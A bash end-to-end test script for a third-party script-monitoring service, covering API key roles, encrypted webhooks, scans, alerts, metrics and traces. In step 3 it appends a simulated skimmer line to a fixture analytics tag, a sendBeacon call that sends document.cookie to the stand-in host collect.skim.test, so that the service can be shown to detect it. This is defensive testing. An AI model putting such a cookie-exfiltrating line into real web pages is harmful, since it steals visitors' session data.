#!/usr/bin/env bash
# End to end against the Compose stack: PostgreSQL, the API, the worker, Jaeger, the
# fixture shop and a webhook receiver, all in containers, talking over the network.
#
#   scripts/e2e.sh            # needs Docker with Compose v2, curl and jq
#
# 1. Keys: a request without one gets 401, a reader that tries to write gets 403.
# 2. An admin key registers the shop, its page and a webhook (whose URL and secret are
#    stored encrypted); the worker takes the baseline scan on its own, and an approval is
#    recorded with the key's name as actor.
# 3. The vendor's analytics tag is "compromised" on disk; an operator key asks for a scan
#    now, and the receiver must get a verified findings.raised alert naming the tag.
# 4. Prometheus metrics on the API and the worker, and traces in Jaeger, show it happened.
set -euo pipefail
cd "$(dirname "$0")/.."

compose=(docker compose -f compose.yaml -f compose.e2e.yaml --profile tracing)
api=http://127.0.0.1:8080
tag=examples/fixture-cdn/analytics/v2/tag.js

export SENTINEL_OTEL_EXPORTER=otlp
# A throwaway key for this run: the API seals webhook credentials, the worker opens them.
SENTINEL_WEBHOOK_KEYS="e2e=$(openssl rand -base64 32)"
export SENTINEL_WEBHOOK_KEYS
E2E_OUT=$(mktemp -d)
export E2E_OUT
chmod 777 "$E2E_OUT"
cp "$tag" "$E2E_OUT/tag.js.orig"

finish() {
  status=$?
  cp "$E2E_OUT/tag.js.orig" "$tag"
  if [ "$status" -ne 0 ]; then
    echo "e2e failed; container logs follow" >&2
    "${compose[@]}" --profile receiver logs --no-color --tail 200 >&2 || true
  fi
  "${compose[@]}" --profile receiver down -v --remove-orphans >/dev/null 2>&1 || true
  exit "$status"
}
trap finish EXIT

# Poll a command until it succeeds or the deadline (seconds) passes.
wait_for() {
  local deadline=$1
  shift
  for _ in $(seq 1 "$deadline"); do
    if "$@" >/dev/null 2>&1; then return 0; fi
    sleep 1
  done
  echo "timed out waiting for: $*" >&2
  return 1
}

"${compose[@]}" up -d --build
# Poll rather than `up --wait`, which some Compose versions fail on one-shot services
# (migrate exits once the schema is up).
wait_for 180 curl -sf "$api/readyz"
wait_for 60 curl -sf http://127.0.0.1:8001/analytics/v2/tag.js
wait_for 60 curl -sf http://127.0.0.1:9464/metrics
wait_for 60 curl -sf http://127.0.0.1:16686/

key() { "${compose[@]}" exec -T api sentinel keys create "$1" --role "$2" --token-only | tr -d '\r'; }
admin=$(key e2e-admin admin)
operator=$(key e2e-ops operator)
reader=$(key e2e-dashboard reader)

as() {
  local token=$1
  shift
  curl -sS -H "authorization: Bearer $token" -H 'content-type: application/json' "$@"
}
code() { curl -s -o /dev/null -w '%{http_code}' "$@"; }

echo "--- 1. keys"
test "$(code "$api/v1/sites")" = 401
test "$(code -H "authorization: Bearer $reader" -X POST "$api/v1/sites" \
  -H 'content-type: application/json' -d '{"name": "x", "allowed_origins": ["http://shop:8000"]}')" = 403
as "$reader" "$api/v1/sites" | jq -e '.sites == []'
# The image ships the triage page; serving it grants nothing (the /v1 check above holds).
curl -sf -o /dev/null -D - "$api/triage" | tr -d '\r' | grep -qi "^content-security-policy: default-src 'none'"
test "$(code "$api/triage/app.js")" = 200

echo "--- 2. register, baseline, approve"
as "$admin" -f -X POST "$api/v1/sites" \
  -d '{"name": "demo", "allowed_origins": ["http://shop:8000"]}' >/dev/null
as "$admin" -f -X POST "$api/v1/sites/demo/pages" -d '{"url": "http://shop:8000/index.html"}' >/dev/null
created=$(as "$admin" -f -X POST "$api/v1/webhooks" \
  -d '{"name": "ops", "url": "http://receiver:9100/hooks", "min_severity": "low"}')
jq -e '.encrypted and .key_ids == ["e2e"] and .url == "http://receiver:9100/hooks"' <<< "$created"
secret=$(jq -r .secret <<< "$created")
# The database holds only ciphertext: neither the URL nor the secret appears in the row.
row=$("${compose[@]}" exec -T postgres psql -U sentinel -d sentinel -Atc \
  "SELECT url || ' ' || secret FROM webhooks WHERE name = 'ops'" | tr -d '\r')
[[ "$row" == "sealed:v1:e2e:"*" sealed:v1:e2e:"* ]]
if grep -qF -e receiver -e "$secret" <<< "$row"; then exit 1; fi
WEBHOOK_SECRET=$secret "${compose[@]}" --profile receiver up -d receiver

# A new site is due at once: the worker (polling every second here) takes the baseline.
baseline() { as "$reader" "$api/v1/sites/demo/schedule" | jq -e '.last_success_at != null'; }
wait_for 60 baseline
as "$reader" "$api/v1/sites/demo/scans" \
  | jq -e '.scans | length == 1 and .[0].trigger == "schedule" and .[0].findings_new == 0'
script_id=$(as "$reader" "$api/v1/sites/demo/scripts" \
  | jq -r '.scripts[] | select(.locator | endswith("/analytics/v2/tag.js")) | .id')
test -n "$script_id"
as "$admin" -f -X POST "$api/v1/sites/demo/scripts/$script_id/approve" \
  -d '{"justification": "Analytics tag reviewed for the e2e test."}' | jq -e '.status == "approved"'
# The actor is the key's name, and a request can't claim another one.
as "$reader" "$api/v1/sites/demo/audit" \
  | jq -e '.events[0].action == "script.approved" and .events[0].actor == "e2e-admin"'
test "$(code -H "authorization: Bearer $admin" -H 'content-type: application/json' -X POST \
  "$api/v1/sites/demo/scripts/$script_id/reject" -d '{"actor": "alice", "reason": "x"}')" = 422

echo "--- 3. compromise the vendor mid-run"
echo 'navigator.sendBeacon("https://collect.skim.test/c", document.cookie);' >> "$tag"
as "$operator" -f -X POST "$api/v1/sites/demo/schedule/run-now" >/dev/null
alert() {
  jq -s -e 'any(.[]; .verified and .payload.type == "findings.raised"
                and .payload.site == "demo" and .payload.data.trigger == "schedule"
                and any(.payload.data.findings[]; .kind == "script.changed"
                        and (.locator | endswith("/analytics/v2/tag.js"))))' \
    "$E2E_OUT/alerts.jsonl"
}
wait_for 90 alert
as "$reader" "$api/v1/sites/demo/scripts/$script_id" | jq -e '.status == "pending"'
as "$reader" "$api/v1/alerts?site=demo" | jq -e '.alerts[0].kind == "findings.raised"'

echo "--- 4. metrics and traces"
# metric NAME TEXT [LABEL=VALUE...]: the sum of NAME's samples carrying every given label.
metric() {
  local name=$1 text=$2
  shift 2
  local lines
  lines=$(grep -E "^${name}(\{|\s)" <<<"$text" || true)
  for label in "$@"; do
    lines=$(grep -F "${label%%=*}=\"${label#*=}\"" <<<"$lines" || true)
  done
  awk '{s += $NF} END {print s + 0}' <<<"$lines"
}
api_metrics=$(curl -sf "$api/metrics")
test "$(metric sentinel_auth_failures_total "$api_metrics" reason=missing)" -ge 1
test "$(metric sentinel_auth_failures_total "$api_metrics" reason=forbidden)" -ge 1
test "$(metric sentinel_http_requests_total "$api_metrics" method=POST \
  'route=/v1/sites/{name}/schedule/run-now' status=200)" -eq 1
worker_metrics=$(curl -sf http://127.0.0.1:9464/metrics)
test "$(metric sentinel_scans_total "$worker_metrics" trigger=schedule status=completed)" -ge 2
test "$(metric sentinel_findings_raised_total "$worker_metrics" kind=script.changed)" -ge 1
test "$(metric sentinel_webhook_attempts_total "$worker_metrics" outcome=delivered)" -ge 1
# Spans are exported in batches every few seconds.
traced() {
  curl -sf "http://127.0.0.1:16686/api/traces?service=$1&operation=$2&limit=5" \
    | jq -e '.data | length >= 1'
}
wait_for 60 traced script-sentinel-worker scan
wait_for 60 traced script-sentinel-worker webhook.deliver
wait_for 60 traced script-sentinel 'POST%20/v1/sites/%7Bname%7D/scripts/%7Bscript_id%7D/approve'

echo "--- 5. a key limited to one site"
as "$admin" -f -X POST "$api/v1/sites" \
  -d '{"name": "other", "allowed_origins": ["http://shop:8000"]}' >/dev/null
scoped=$("${compose[@]}" exec -T api sentinel keys create e2e-demo-team --role operator \
  --site demo --token-only | tr -d '\r')
as "$scoped" "$api/v1/sites" | jq -e '[.sites[].name] == ["demo"]'
as "$scoped" "$api/v1/alerts" | jq -e '.alerts | length >= 1 and all(.[]; .site == "demo")'
test "$(code -H "authorization: Bearer $scoped" "$api/v1/sites/other")" = 404
test "$(code -H "authorization: Bearer $scoped" "$api/v1/csp/ingest")" = 403
as "$reader" "$api/v1/sites" | jq -e '[.sites[].name] == ["demo", "other"]'

echo "e2e passed"
